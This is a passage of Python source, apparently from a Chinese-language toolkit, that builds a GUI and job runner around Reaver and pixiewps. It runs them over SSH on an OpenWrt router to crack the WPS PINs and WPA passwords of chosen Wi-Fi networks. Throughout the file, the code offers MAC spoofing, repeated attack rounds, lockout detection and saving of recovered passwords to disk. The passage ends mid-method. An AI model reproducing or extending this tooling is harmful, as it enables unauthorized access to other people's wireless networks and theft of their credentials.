import datetime
import enum
import getpass
import os.path
import re
import select
import time
import typing
import random

import PySide6
import paramiko
try:
    import wpspin
except ImportError:
    class WPSpin:
        def __init__(self, *args, **kwargs):
            pass

        def generate(self, mode, bssid):
            return ''

        def getList(self, bssid):
            return []

    wpspin = type('wpspin', (), {'WPSpin': WPSpin})
from PySide6.QtCore import Qt, QStandardPaths
from PySide6.QtGui import QMovie, QIcon
from PySide6.QtWidgets import (QLabel, QDialog, QLineEdit,
                               QGridLayout, QApplication, QHBoxLayout,
                               QCheckBox, QDoubleSpinBox, QRadioButton,
                               QButtonGroup, QPushButton, QTextBrowser,
                               QMessageBox, QFileDialog, QSpinBox)

from _globals import Global
from message import Message
from mlib.atc_api import AtcApi
from mlib.file_tool import unique_filename
from mlib.shell_exec import ShellExec
from mlib.ssh_utils import SSHClientWarp
from mlib.widgets.tool_group_box import ToolGroupBox
from modules.ui_manager.network_manager.packet_capture.openwrt.core.reaver import OpenwrtReaverEnvironmentCheckJob
from modules.ui_manager.network_manager.packet_capture.joblib import JobPool, PCMessageBase, \
    ReportType
from modules.ui_manager.network_manager.packet_capture.public.core import AbstractJob
from modules.ui_manager.network_manager.packet_capture.public.openwrt import OPCContext
from modules.ui_manager.network_manager.packet_capture.openwrt.public.env_clean import JobPoolCleanAction
from modules.ui_manager.network_manager.packet_capture.openwrt.public.env_init import JobPoolInitAction
from modules.ui_manager.network_manager.packet_capture.public.pc_message import PCMessage
from utils import Utils

"""
Reaver Output Format:

MAC地址：00:11:22:33:44:55
信号名称：AP-SSID
PIN码：12345678
密码：12345678
------------------------------
MAC地址：00:11:22:33:44:55
信号名称：AP-SSID
PIN码：12345678
提示：请手动使用高级pin输入上面的PIN码再pin一下
"""

REAVER_HELP = """\
-N  不发送NACK信息（如果一直pin不动，可以尝试这个参数）
-r  x:y 每x次pin后等待y秒 100:10
-l  AP锁定WPS后等待时间
-a  对目标AP自动检测高级参数
-S  使用小DH关键值提高速度（推荐使用）
-x  10次意外失败后等待时间，默认0秒
"""


class GridLayout:
    def __init__(self, grid, row=0, colum=0):
        self.grid: QGridLayout = grid
        self._row = row
        self._colum = colum

    def row(self):
        self._row += 1
        self._colum = 0

    def colum(self, colum=1):
        self._colum += colum

    def add_widget(self, widget):
        self.grid.addWidget(widget, self._row, self._colum, 1, 1)
        self._colum += 1

    def add_layout(self, layout):
        self.grid.addLayout(layout, self._row, self._colum, 1, 1)
        self._colum += 1

    def add_item(self, item):
        self.grid.addWidget(item, self._row, self._colum, 1, 1)
        self._colum += 1


class ReaverContext:
    """
    Reaver上下文，用于在Pin的时候为Reaver工具提供设置参数
    """

    class PinMode(enum.IntEnum):
        Normal = enum.auto()  # 正常Pin
        Second = enum.auto()  # 秒Pin
        Offline = enum.auto()  # 离线Pin
        # SecondCombinationOffline
        SCO = enum.auto()  # 秒Pin and 离线Pin

        @classmethod
        def get_name(cls, mode):
            """
            返回指定模式对应的名称
            :param mode:
            :return:
            """
            if mode == cls.Normal:
                return "常规pin"
            elif mode == cls.Second:
                return '秒pin'
            elif mode == cls.Offline:
                return '离线pin'
            elif mode == cls.SCO:
                return '组合pin'
            else:
                raise ValueError("不支持的的Pin模式：{}".format(mode))

        @classmethod
        def get_step(cls, mode):
            """
            返回指定模式可能需要的Pin次数
            :param mode:
            :return:
            """
            if mode == cls.Normal:
                return 1
            elif mode == cls.Second:
                return 1
            elif mode == cls.Offline:
                return 2
            elif mode == cls.SCO:
                return 3
            else:
                raise ValueError("不支持的的Pin模式：{}".format(mode))

    def __init__(self):
        self.pin_speed = 1.0  # 攻击速率
        self.pin_timeout = 5.0  # 超时等待时间
        self.param = '-S -N -l 30'  # 附加参数
        self.mac = ''  # 伪装MAC
        self.mac_enable = False  # 启动伪装MAC
        self.sort_code = None  # 排序进度码
        self.random_sort_code = False  # 随机排序进度码
        self.pin_code = ''  # 部分已知Pin码
        self.restore_file = None  # 进度恢复文件
        self.mode = self.PinMode.SCO  # 攻击模式
        self.sub_mode = self.PinMode.Normal  # 正在进行的子攻击模式
        self._wheel = 1  # 攻击轮数

    @property
    def wheel(self):
        return self._wheel

    @wheel.setter
    def wheel(self, value):
        self._wheel = min(max(value, 1), 20)


class _JobPool(JobPool):
    context: OPCContext

    def __init__(self, context: OPCContext, parent=None):
        super().__init__(context, 1, parent)
        self.set_init(JobPoolInitAction())
        self.set_clean(JobPoolCleanAction())


class _ReaverJobPool(_JobPool):
    def __init__(self, context: OPCContext, parent=None):
        super().__init__(context, parent)
        self.name = 'ReaverJobPool'

    def init(self, reaver_context):
        if self.status != JobPool.JPStatus.Stop:
            return

        self.jobs.clear()
        self.jobs.append(
            OpenwrtReaverEnvironmentCheckJob(self.context)
        )
        self.jobs.append(
            ReaverJob(self.context, reaver_context)
        )


# pin窗口

class ReaverHelpDialog(QDialog):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.grid = QGridLayout(self)
        self.text_browser = QTextBrowser(self)
        self.text_browser.setText(REAVER_HELP)
        self.grid.addWidget(self.text_browser, 0, 0, 1, 1)
        self.resize(500, 240)


class ReaverInterface(QDialog):
    def __init__(self, context: OPCContext, parent=None):
        super().__init__(parent)
        self.setWindowTitle("高级Pin工具")
        self.context = context
        self.wifi_number = sum([1 for wifi in context.wifi_table.values() if wifi['use'] and wifi['wps']])
        self.loading_gif = ":/icons/images/icons/loading.gif"
        self.loading_movie = QMovie(self.loading_gif)

        self.setup_ui()
        self.slots()
        self._reaver_pool = _ReaverJobPool(self.context)

    def setup_ui(self):
        self.grid = QGridLayout(self)
        hbox = QHBoxLayout()
        self.option_widget = self.create_option()
        hbox.addWidget(self.option_widget)
        action_widget = self.create_action()
        hbox.addWidget(action_widget)
        self.grid.addLayout(hbox, 0, 0, 1, 1)
        self.adjust_disable()

    def slots(self):
        self.loading_movie.frameChanged.connect(self.update_movie_buttons)

        self.additional_parameter_help.clicked.connect(lambda: ReaverHelpDialog().exec())
        self.open_progress.clicked.connect(self.on_open_progress_clicked)
        self.pin_time.valueChanged.connect(lambda value: setattr(self.context, 'pin_auto_finish', value))

        self.pin_radio.toggled.connect(self.adjust_disable)
        self.second_pin_radio.toggled.connect(self.adjust_disable)
        self.offline_pin_radio.toggled.connect(self.adjust_disable)

        self.pin_btn.clicked.connect(self.switch_pin)
        self.pretend_mac_check_box.stateChanged.connect(self.switch_pretend_mac)
        self.switch_pretend_mac()
        self.context.message.post_message.connect(self.on_post_message)
        self.context.config.value_changed.connect(self.on_config_change)

    def update_wifi_use_state(self, use_captured=True):
        wifi_table = self.context.wifi_table
        count = len(wifi_table)
        use_count = 0
        captured_count = 0
        wps_count = 0
        for bssid, wifi in wifi_table.items():
            if not wifi['use']:
                continue
            use_count += 1
            if wifi['wps'] and not wifi['wps_locked']:
                wps_count += 1
            if use_captured and wifi['captured']:
                captured_count += 1
        return count, use_count, captured_count, wps_count

    def switch_pin(self):
        if self.pin_btn.text() == "开始":
            self.start_pin()
        else:
            self.stop_pin()

    def start_pin(self):
        if self._reaver_pool.status != JobPool.JPStatus.Stop:
            return
        count, use_count, captured_count, wps_count = self.update_wifi_use_state()
        # 没有扫描信号或没有勾选wifi
        if count == 0 or wps_count == 0:
            if count == 0:
                msg = '检测到还没有扫描wifi，请先开始扫描'
            else:
                msg = 'wifi列表中没有wifi信号，或没有勾选想要抓取的wifi'
            Message.error(msg, self)
            return

        reaver_context = ReaverContext()
        reaver_context.pin_speed = self.pin_speed.value()
        reaver_context.pin_timeout = self.pin_timeout.value()
        reaver_context.wheel = self.pin_wheel.value()
        reaver_context.param = self.additional_parameter.text()
        reaver_context.mac = self.pretend_mac.text()
        reaver_context.mac_enable = self.pretend_mac_check_box.isChecked()
        reaver_context.sort_code = self.sort_pin_code.text()
        reaver_context.random_sort_code = self.random_sort_check_box.isChecked()
        reaver_context.pin_code = self.portion_pin_code.text()
        reaver_context.restore_file = self.restore_progress.text()
        if self.pin_radio.isChecked():
            reaver_context.mode = ReaverContext.PinMode.Normal
        elif self.second_pin_radio.isChecked():
            reaver_context.mode = ReaverContext.PinMode.Second
        else:
            reaver_context.mode = ReaverContext.PinMode.Offline
        self._reaver_pool.init(reaver_context)
        self._reaver_pool.start()

    def stop_pin(self):
        if self._reaver_pool.status == JobPool.JPStatus.Running:
            self._reaver_pool.stop()
            # self._reaver_pool.wait()
        else:
            self.context.report(ReportType.Info, '没有需要停止的任务')

    def on_pool_finished(self):
        self.pin_btn.setText("开始")
        self.pin_radio.setEnabled(True)
        self.second_pin_radio.setEnabled(True)
        self.offline_pin_radio.setEnabled(True)
        self.option_widget.setEnabled(True)

    def create_option(self):
        option_widget = ToolGroupBox(Qt.Orientation.Vertical, self)
        # grid_layout = QGridLayout(option_widget)
        grid = GridLayout(option_widget.layout())

        # 时间控制
        grid.row()
        self.pin_speed_label = QLabel("Pin速率", option_widget)
        hbox = QHBoxLayout()
        self.pin_speed = QDoubleSpinBox(option_widget)
        self.pin_speed.setDecimals(1)
        self.pin_speed.setRange(0, 100)
        self.pin_speed.setValue(1)
        self.pin_speed.setSuffix("秒")
        self.pin_timeout_label = QLabel("超时时间", option_widget)
        self.pin_timeout = QDoubleSpinBox(option_widget)
        self.pin_timeout.setDecimals(1)
        self.pin_timeout.setRange(0, 100)
        self.pin_timeout.setValue(5)
        self.pin_timeout.setSuffix("秒")
        hbox.addWidget(self.pin_speed)
        hbox.addWidget(self.pin_timeout_label)
        hbox.addWidget(self.pin_timeout)
        grid.add_widget(self.pin_speed_label)
        grid.add_layout(hbox)

        # 攻击时间
        grid.row()
        self.pin_time_label = QLabel("攻击时间", option_widget)
        self.pin_time = QSpinBox(option_widget)
        self.pin_time.setRange(0, 3600)
        self.pin_time.setValue(1)
        self.pin_time.setSuffix("秒")
        self.pin_time.setToolTip('在指定时间内没有Pin出信号则跳过当前信号攻击下一个信号，\n'
                                 '范围是：1-3600，设置为0则不自动停止')
        self.pin_time.setValue(self.context.pin_auto_finish)
        grid.add_widget(self.pin_time_label)
        grid.add_widget(self.pin_time)

        # 攻击轮数
        grid.row()
        self.pin_wheel_label = QLabel("攻击轮数", option_widget)
        self.pin_wheel = QSpinBox(option_widget)
        self.pin_wheel.setRange(1, 20)
        self.pin_wheel.setValue(1)
        self.pin_wheel.setSuffix("轮")
        self.pin_wheel.setToolTip('攻击失败尝试攻击的次数，\n'
                                  '范围是：1-20')
        grid.add_widget(self.pin_wheel_label)
        grid.add_widget(self.pin_wheel)

        # 附加参数
        grid.row()
        self.additional_parameter_label = QLabel("附加参数", option_widget)
        grid.add_widget(self.additional_parameter_label)

        hbox = QHBoxLayout()
        self.additional_parameter = QLineEdit(option_widget)
        self.additional_parameter.setText("-S -N -l 30")
        self.additional_parameter.setClearButtonEnabled(True)
        self.additional_parameter_help = QPushButton(option_widget)
        self.additional_parameter_help.setIcon(QIcon(":/icons/images/icons/helper.png"))

        hbox.addWidget(self.additional_parameter)
        hbox.addWidget(self.additional_parameter_help)
        grid.add_layout(hbox)

        # 伪装MAC
        grid.row()
        self.pretend_mac_label = QLabel("伪装MAC", option_widget)
        grid.add_widget(self.pretend_mac_label)
        hbox = QHBoxLayout()
        self.pretend_mac = QLineEdit(option_widget)
        self.pretend_mac.setPlaceholderText("00:00:00:00:00:00")
        self.pretend_mac_check_box = QCheckBox(option_widget)
        self.pretend_mac_check_box.setText("启用")
        hbox.addWidget(self.pretend_mac)
        hbox.addWidget(self.pretend_mac_check_box)
        grid.add_layout(hbox)

        # 排序pin码
        grid.row()
        self.sort_pin_code_label = QLabel("排序Pin码", option_widget)
        grid.add_widget(self.sort_pin_code_label)
        hbox = QHBoxLayout()
        self.sort_pin_code = QLineEdit(self)
        self.sort_pin_code.setText("0123456789")
        self.random_sort_check_box = QCheckBox(option_widget)
        self.random_sort_check_box.setText("随机")
        hbox.addWidget(self.sort_pin_code)
        hbox.addWidget(self.random_sort_check_box)
        grid.add_layout(hbox)

        # 部分Pin码
        grid.row()
        self.portion_pin_code_label = QLabel("部分Pin码", option_widget)
        self.portion_pin_code = QLineEdit(self)
        self.portion_pin_code.setPlaceholderText("取值：[前4位, 全部8位]")
        grid.add_widget(self.portion_pin_code_label)
        grid.add_widget(self.portion_pin_code)

        # 恢复进度
        grid.row()
        self.restore_progress_label = QLabel("恢复进度", option_widget)
        hbox = QHBoxLayout()
        self.restore_progress = QLineEdit(self)
        self.restore_progress.setPlaceholderText('选择<.wpc>文件')
        self.open_progress = QPushButton(self)
        self.open_progress.setIcon(QIcon(":/icons/images/icons/cil-media-play.png"))
        hbox.addWidget(self.restore_progress)
        hbox.addWidget(self.open_progress)
        grid.add_widget(self.restore_progress_label)
        grid.add_layout(hbox)
        return option_widget

    def switch_pretend_mac(self):
        self.pretend_mac.setEnabled(self.pretend_mac_check_box.isChecked())

    def switch_sort_pin_code(self):
        self.sort_pin_code.setEnabled(self.random_sort_check_box.isChecked())

    def adjust_disable(self):

        self.sort_pin_code_label.setEnabled(True)
        self.sort_pin_code.setEnabled(True)
        self.random_sort_check_box.setEnabled(True)
        self.portion_pin_code_label.setEnabled(True)
        self.portion_pin_code.setEnabled(True)
        self.restore_progress_label.setEnabled(True)
        self.restore_progress.setEnabled(True)
        self.open_progress.setEnabled(True)

        if self.pin_radio.isChecked():
            self.restore_progress_label.setEnabled(True)
            self.restore_progress.setEnabled(True)
            self.open_progress.setEnabled(True)
        elif self.second_pin_radio.isChecked():
            self.sort_pin_code_label.setDisabled(True)
            self.sort_pin_code.setDisabled(True)
            self.random_sort_check_box.setDisabled(True)
            # 进度恢复
            self.restore_progress_label.setDisabled(True)
            self.restore_progress.setDisabled(True)
            self.open_progress.setDisabled(True)
        elif self.offline_pin_radio.isChecked():
            self.sort_pin_code_label.setDisabled(True)
            self.sort_pin_code.setDisabled(True)
            self.random_sort_check_box.setDisabled(True)

            self.portion_pin_code_label.setDisabled(True)
            self.portion_pin_code.setDisabled(True)
            # 进度恢复
            self.restore_progress_label.setDisabled(True)
            self.restore_progress.setDisabled(True)
            self.open_progress.setDisabled(True)

        if self.wifi_number > 1:
            self.portion_pin_code_label.setDisabled(True)
            self.portion_pin_code.setDisabled(True)

            # 进度恢复
            self.restore_progress_label.setDisabled(True)
            self.restore_progress.setDisabled(True)
            self.open_progress.setDisabled(True)

    def on_config_change(self, key, value):
        """
        配置文件变更监控
        :param key:
        :param value:
        :return:
        """
        if key == 'pmkid.openwrt.pin_auto_finish':
            self.pin_time.blockSignals(True)
            self.pin_time.setValue(value)
            self.pin_time.blockSignals(False)

    def on_open_progress_clicked(self):
        """
        打开进度恢复文件路径
        :return:
        """
        desktop_dir, = QStandardPaths.standardLocations(QStandardPaths.DesktopLocation)
        filepath, file_type = QFileDialog.getOpenFileName(self, 'Pin进度恢复', desktop_dir,
                                                          filter='Pin进度恢复文件 (*.wpc)')
        self.restore_progress.setText(filepath)

    def on_post_message(self, msg, msg_type: PCMessage):
        """
        消息处理
        :param msg:
        :param msg_type:
        :return:
        """
        if msg_type == PCMessage.JobStart:
            pass
        elif msg_type == PCMessage.JobStop:
            pass
        elif msg_type == PCMessage.PoolStart:
            pool = msg
            if pool == self._reaver_pool:
                button = self.pin_btn
                text = "停止"
                button.setText(text)
                self.loading_movie.start()
                self.pin_radio.setDisabled(True)
                self.second_pin_radio.setDisabled(True)
                self.offline_pin_radio.setDisabled(True)
                self.option_widget.setDisabled(True)
        elif msg_type == PCMessage.PoolStop:
            pool = msg
            if pool == self._reaver_pool:
                button = self.pin_btn
                text = "开始"
                button.setText(text)
                self.loading_movie.stop()
                button.setIcon(QIcon())
                self.pin_radio.setEnabled(True)
                self.second_pin_radio.setEnabled(True)
                self.offline_pin_radio.setEnabled(True)
                self.option_widget.setEnabled(True)

    def update_movie_buttons(self):
        self.pin_btn.setIcon(self.loading_movie.currentPixmap())
        QApplication.processEvents()

    def create_action(self):
        group_box = ToolGroupBox(Qt.Orientation.Vertical, self)
        buttons = QButtonGroup(group_box)
        self.pin_radio = QRadioButton("Pin", group_box)
        self.second_pin_radio = QRadioButton("秒Pin", group_box)
        self.offline_pin_radio = QRadioButton("离线Pin", group_box)
        self.pin_radio.setChecked(True)
        buttons.addButton(self.pin_radio)
        buttons.addButton(self.second_pin_radio)
        buttons.addButton(self.offline_pin_radio)
        group_box.add_widget(self.pin_radio)
        group_box.add_widget(self.second_pin_radio)
        group_box.add_widget(self.offline_pin_radio)

        self.pin_btn = QPushButton("开始", group_box)
        group_box.add_widget(self.pin_btn)
        return group_box

    def create_console(self):
        console = QTextBrowser(self)
        return console

    def closeEvent(self, arg__1: PySide6.QtGui.QCloseEvent) -> None:
        if self._reaver_pool.is_running:
            if QMessageBox.information(self,
                                       "信息",
                                       "你确定要停止Pin吗？",
                                       QMessageBox.Ok,
                                       QMessageBox.Cancel):
                self._reaver_pool.stop()
                self._reaver_pool.wait()
            else:
                arg__1.ignore()
                return
        super(ReaverInterface, self).closeEvent(arg__1)

    def stop(self):
        if self._reaver_pool.is_running:
            self._reaver_pool.stop()
            self._reaver_pool.wait()
        self.close()


class SSHCommandCtl:
    def __init__(self, cmd, ssh_warp):
        self._cmd = cmd
        self._pid: int = 0
        self._channel: paramiko.Channel = None
        self._exec_result = None
        self._return_code = 0
        self._ssh_warp: SSHClientWarp = ssh_warp

    def start(self):
        if self._pid != 0:
            return
        self._pid = 0
        self._channel = None

        cmd_out = self._ssh_warp.exec(self._cmd, get_pty=True)
        stdout = cmd_out[1]
        channel = stdout.buffer.channel  # 通道
        channel: paramiko.Channel
        self._channel = channel
        self._exec_result = cmd_out

    def stop(self):
        if self._channel and not self._channel.exit_status_ready():
            self._channel.close()
            self._channel.close()
        self._exec_result = None
        self._channel = None
        self._pid = 0

    def poll(self) -> typing.Union[typing.NoReturn, int]:
        if self._channel:
            if self._channel.exit_status_ready():
                self._exec_result = None
                return self._channel.exit_status
            else:
                return None
        if self._exec_result != None:
            self._exec_result = None
        return 0

    @property
    def stdin(self):
        return self._exec_result[0] if self._exec_result else None

    @property
    def stdout(self):
        return self._exec_result[1] if self._exec_result else None

    @property
    def stderr(self):
        return self._exec_result[2] if self._exec_result else None

    @property
    def channel(self):
        return self._channel


class ReaverJob(AbstractJob):
    """
    -N 不发送NACK信息（如果一直pin不动，可以尝试这个参数）
    -n 对目标AP总是发送NACK，默认自动
    -t 收包超时，默认5秒
    -r x:y 每x次pin后等待y秒 100:10
    -l AP锁定WPS后等待时间
    -d pin间延时，默认1秒
    -5 使用5G频道
    -a 对目标AP自动检测高级参数
    -c 信号的频道，如果不指定会自动扫描
    -m 指定本机MAC地址，在AP有MAC过滤的时候需要使用
    -s 接着上次pin到的位置继续
    -S 使用小DH关键值提高速度（推荐使用）
    -x 10次意外失败后等待时间，默认0秒
    -q 只显示关键信息 -vvv
    -p 手动指定pin
    """

    name = "ReaverJob"
    context: OPCContext
    custom_data: ReaverContext

    log_handlers = []

    def _max_lines_handler(self, data: dict, line: str, lines: typing.List[str]):
        if self.context.pin_auto_finish == 0:
            return False
        if self.reaver_context.wheel < 2:
            return False
        if self.reaver_context.sub_mode == ReaverContext.PinMode.Offline:
            return False
        if len(lines) >= 200:
            return True
        return False

    def _failed_to_recover_wpa_key_handler(self, data: dict, line: str, lines: typing.List[str]):
        """
        检查到'Failed to recover WPA key'这个警告的时候，就没有希望pin下去了。
        :param context:
        :param data:
        :param line:
        :param lines:
        :return:
        """

        if 'Failed to recover WPA key' in line:
            return True
        return False

    def _warning_detected_handler(self, data: dict, line: str, lines: typing.List[str]):
        """
        检查到'WARNING: Detected'这个警告的时候，就没有希望pin下去了。
        :param context:
        :param data:
        :param line:
        :param lines:
        :return:
        """
        if self.context.pin_auto_finish == 0:
            return False
        if self.reaver_context.wheel < 2:
            return False
        if self.reaver_context.sub_mode == ReaverContext.PinMode.Offline:
            return False

        if 'WARNING: Detected' in line:
            return True
        return False

    def _sending_authentication_request_handler(self, data: dict, line: str, lines: typing.List[str]):
        """
        检查到发送请求被拒的时候超过5次，就没有希望pin下去了。
        :param context:
        :param data:
        :param line:
        :param lines:
        :return:
        """
        if self.context.pin_auto_finish == 0:
            return False
        if self.reaver_context.wheel < 2:
            return False
        if self.reaver_context.sub_mode == ReaverContext.PinMode.Offline:
            return False
        if 'sending_authentication_request' not in data:
            data['sending_authentication_request'] = 0
        if 'Sending authentication request' in line:
            data['sending_authentication_request'] += 1
        if data['sending_authentication_request'] >= 10:
            return True
        return False

    def _error_code_handler(self, data: dict, line: str, lines: typing.List[str]):
        """
        检查到这些进制的时候，没有希望pin下去了。 "0x02" "0x03" "0x04"
        :param context:
        :param data:
        :param line:
        :param lines:
        :return:
        """
        if self.reaver_context.sub_mode == ReaverContext.PinMode.Offline:
            return False
        # "0x02" -e "0x03" -e "0x04"
        if re.search(r'0x02|0x03|0x04', line, re.I):
            return True
        return False

    def _sending_eapol_start_request_handler(self, data: dict, line: str, lines: typing.List[str]):
        """
        检查到发送请求被拒的时候超过5次，就没有希望pin下去了
        :param context:
        :param data:
        :param line:
        :param lines:
        :return:
        """
        if self.context.pin_auto_finish == 0:
            return False
        if self.reaver_context.wheel < 2:
            return False
        if self.reaver_context.sub_mode == ReaverContext.PinMode.Offline:
            return False
        if 'sending_eapol_start_request' not in data:
            data['sending_eapol_start_request'] = 0
        if 'Sending EAPOL START request' in line:
            data['sending_eapol_start_request'] += 1
        if data['sending_eapol_start_request'] >= 10:
            return True
        return False

    def _try_count_handler(self, data: dict, line: str, lines: typing.List[str]):
        """
        检查到Pin多次则失败  "Trying pin" "Probando pin"
        :param context:
        :param data:
        :param line:
        :param lines:
        :return:
        """
        if self.context.pin_auto_finish == 0:
            return False
        if self.reaver_context.wheel < 2:
            return False
        if self.reaver_context.sub_mode == ReaverContext.PinMode.Offline:
            return False

        if 'trying_pin' not in data:
            data['trying_pin'] = 0
        if 'Trying pin' in line or 'Probando pin' in line:
            data['trying_pin'] += 1
        if data['trying_pin'] >= 10:
            return True
        return False

    log_handlers.append(_max_lines_handler)
    log_handlers.append(_failed_to_recover_wpa_key_handler)
    log_handlers.append(_warning_detected_handler)
    log_handlers.append(_sending_authentication_request_handler)
    log_handlers.append(_error_code_handler)
    log_handlers.append(_sending_eapol_start_request_handler)
    log_handlers.append(_try_count_handler)

    def __init__(self, context, reaver_context: ReaverContext):
        super(ReaverJob, self).__init__(context, custom_data=reaver_context)
        self.mode_methods = {
            ReaverContext.PinMode.Normal: self.normal_reaver,
            ReaverContext.PinMode.Second: self.second_reaver,
            ReaverContext.PinMode.Offline: self.offline_reaver,
            ReaverContext.PinMode.SCO: self.sco_reaver,
        }
        self.reaver_context: ReaverContext = self.custom_data
        self.wpspin = wpspin.WPSpin()
        self.start_time = None
        self.progress_time = -self.context.pin_auto_finish
        self.auto_finish = 0
        self.stage = 1

    def create_progress_bar(self):
        mode = self.reaver_context.mode
        text = ReaverContext.PinMode.get_name(mode)
        wps_wifi_table = self.select_wps_table()
        maximum = len(wps_wifi_table)
        self.auto_finish = self.context.pin_auto_finish * maximum
        msg = {
            'type': PCMessage.CreateProgressBar,
            'data': {
                'text': text,
                'icon': None,
                'format': '进度：%v(1)/{}({})秒'.format(self.auto_finish, maximum),  # 180(1)/360(2)
                'minimum': 0,
                'maximum': self.auto_finish,
                'value': 0
            }
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def modify_progress_bar(self, value):
        wps_wifi_table = self.select_wps_table()
        maximum = len(wps_wifi_table)
        msg = {
            'type': PCMessage.ModifyProgressBar,
            'data': {
                'format': '进度：%v({})/{}({})秒'.format(self.stage, self.auto_finish, maximum),  # 180(1)/360(2)
                'maximum': self.auto_finish,
                'value': value
            }
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def update_progress_bar(self, value):
        msg = {
            'type': PCMessage.UpdateProgressBar,
            'data': {
                'value': value
            }
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def delete_progress_bar(self):
        msg = {
            'type': PCMessage.DeleteProgressBar,
            'data': None
        }
        self.context.send_message(msg, PCMessage.ProgressBar)

    def select_wps_table(self):
        result = {}
        for wifi_info in self.context.wifi_table.values():
            # 跳过非WPS信号
            if not wifi_info['use'] or not wifi_info['wps']:
                continue
            result[wifi_info['bssid']] = wifi_info  # 引用字典
        return result

    def job(self):
        context = self.context
        rc = self.reaver_context
        self.progress_time = -context.pin_auto_finish

        self.create_progress_bar()

        self.context.create_work_dir()
        pin_table = {}
        wps_wifi_table = self.select_wps_table()
        self.start_time = time.time()
        for i, wifi_info in enumerate(wps_wifi_table.values()):
            if not self.is_running():
                break
            context.text(f'开始Pin：{wifi_info["essid"]}', '#F8C822')
            bssid = wifi_info['bssid']
            self.stage = i + 1
            self.modify_progress_bar(time.time() - self.start_time)
            mode_method = self.mode_methods.get(self.reaver_context.mode)
            if mode_method is None:
                raise
            # 开始攻击轮数
            for wheel in range(rc.wheel):
                # 每次Pin不一定达到设置的停止时间，这里每次开始Pin之前校正以下开始时间，让显示的进度时间趋于正常
                self._next_progress_time()
                if rc.wheel > 1:
                    if wheel > 0:  # 如果不是第一轮攻击则增加攻击时间
                        self.auto_finish += self.context.pin_auto_finish
                        self.modify_progress_bar(time.time() - self.start_time)
                    context.info(f"正在进行{wheel + 1}/{rc.wheel}轮攻击")
                pin, psk = mode_method(wifi_info)
                if pin or psk:
                    pin_table[bssid] = (pin, psk)
                    if psk:
                        wps_wifi_table[bssid]['captured'] = 1  # ICON ENUM
                    else:
                        wps_wifi_table[bssid]['captured'] = 2  # ICON ENUM
                    self.update_interface()
                    context.text(f'已Pin出：{wifi_info["essid"]}', PCMessageBase.TextColor.brightGreen)
                    break
                else:
                    if rc.mode == rc.PinMode.Normal:
                        if wheel == rc.wheel - 1 or not self.is_running():
                            self.save_session(bssid)  # 如果存在攻击会话，保存攻击会话

                    context.text(f'未能Pin出：{wifi_info["essid"]}', PCMessageBase.TextColor.brightRed)
                    if not self.is_running():  # 如果用户停止攻击则跳出攻击循环
                        break

            self.modify_progress_bar(int(min(time.time() - self.start_time, self.auto_finish)))

        self.update_progress_bar(self.auto_finish)
        self.save_wps_to_txt(pin_table)

        self.context.work_dir.destroy()
        self.delete_progress_bar()

        name = ReaverContext.PinMode.get_name(self.reaver_context.mode)
        self.context.report(ReportType.Info, f"{name}结束！")

    def _next_progress_time(self):
        # 每次Pin不一定达到设置的停止时间，这里每次开始Pin之前校正以下开始时间，让显示的进度时间趋于正常
        self.progress_time += self.context.pin_auto_finish
        self.start_time = time.time() - self.progress_time
        self.modify_progress_bar(time.time() - self.start_time)

    def save_session(self, bssid):
        if self.reaver_context.mode != ReaverContext.PinMode.Normal:
            return
        work_dir = self.context.work_dir
        work_dir.sync_dir()
        files = work_dir.files(('.wpc',))
        for filepath in files:
            filename = os.path.basename(filepath)
            _name = bssid.replace(':', '').upper()
            if filename.startswith(_name):
                ssid = self.context.wifi_table.get(bssid)['essid']
                if AtcApi.call_wait(QMessageBox.information, None,
                                    'Pin进度保存',
                                    f'是否保存信号：{ssid} 的Pin进度以便下次快速恢复？',
                                    QMessageBox.Ok, QMessageBox.Cancel) == QMessageBox.Ok:
                    desktop_dir, = QStandardPaths.standardLocations(QStandardPaths.DesktopLocation)
                    wpc_filepath = os.path.join(desktop_dir, filename)
                    save_path, file_type = AtcApi.call_wait(QFileDialog.getSaveFileName, None,
                                                            "保存Pin进度",
                                                            wpc_filepath, "Pin进度恢复文件 (*.wpc)")
                    ShellExec.cp(filepath, save_path)
                    ShellExec.chown(getpass.getuser(), save_path)
                break

    def save_wps_to_txt(self, pin_table):
        """
        保存秒Pin结果
        :param pin_table:
        :return:
        """
        if not sum([1 for wps in pin_table.values() if wps[0] or wps[1]]):
            # 没有pin信号密码或者pin码
            return
        context = self.context
        day = datetime.date.today()
        lt = time.localtime()
        tm_hour, tm_min, tm_sec = lt.tm_hour, lt.tm_min, lt.tm_sec
        id = 'wps'
        wps_name = f'{day}-{tm_hour}-{tm_min}-{tm_sec}-{id}'
        wps_txt = unique_filename(context.save_dir, wps_name, '.txt')
        with open(wps_txt, 'w') as file:
            for bssid, wps in pin_table.items():
                pin, psk = wps
                wifi_info = self.context.wifi_table[bssid]
                essid = wifi_info['essid']
                file.write(f'MAC地址: {bssid}\n')
                file.write(f'信号名称: {essid}\n')

                file.write(f'PIN码: {pin}\n')
                if psk:
                    file.write(f'密码: {psk}\n')
                else:
                    file.write(f'提示：请手动使用高级pin输入上面的PIN码再pin一下\n')
                file.write('------------------------------\n')
        Utils.open_dir(self.context.save_dir)

    def reaver_args(self, wifi_info):
        """
        组合并返回通用的参数
        :return:
        """

        rc = self.reaver_context
        interface = self.context.interface
        bssid = wifi_info['bssid']
        channel = wifi_info['channel']
        args = [interface, bssid, channel]

        if rc.mac_enable:
            args.extend(('-m', rc.mac.upper()))
        args.extend(('-d', str(rc.pin_speed)))
        args.extend(('-t', str(rc.pin_speed)))
        if self.context.get_working_band() == '5':
            args.append('-5')

        param = rc.param.strip()
        if param:
            args.append(param)
        return args

    def normal_reaver(self, wifi_info):
        """
        常规Pin
        :param wifi_info:
        :return:
        """
        return self._normal_reaver_imp(wifi_info)

    def second_reaver(self, wifi_info):
        """
        秒Pin
        :param wifi_info:
        :return:
        """
        return self._second_reaver_imp(wifi_info)

    def offline_reaver(self, wifi_info):
        """
        离线pin：pixiewps脚本
        [+] WPS PIN: '12345678'
        [+] WPA PSK: 'password'
        [+] AP SSID: 'AP-SSID'

        [+] WPS pin:  61832871
        :param wifi_info:
        :return:
        """
        pin, psk = self._pixiewps_reaver_imp(wifi_info)
        if self.is_running() and (pin and not psk):  # 如果非调试模式用户终止了作业
            # 仅获取到Pin码，继续使用pin码获取密码
            self.auto_finish += self.context.pin_auto_finish
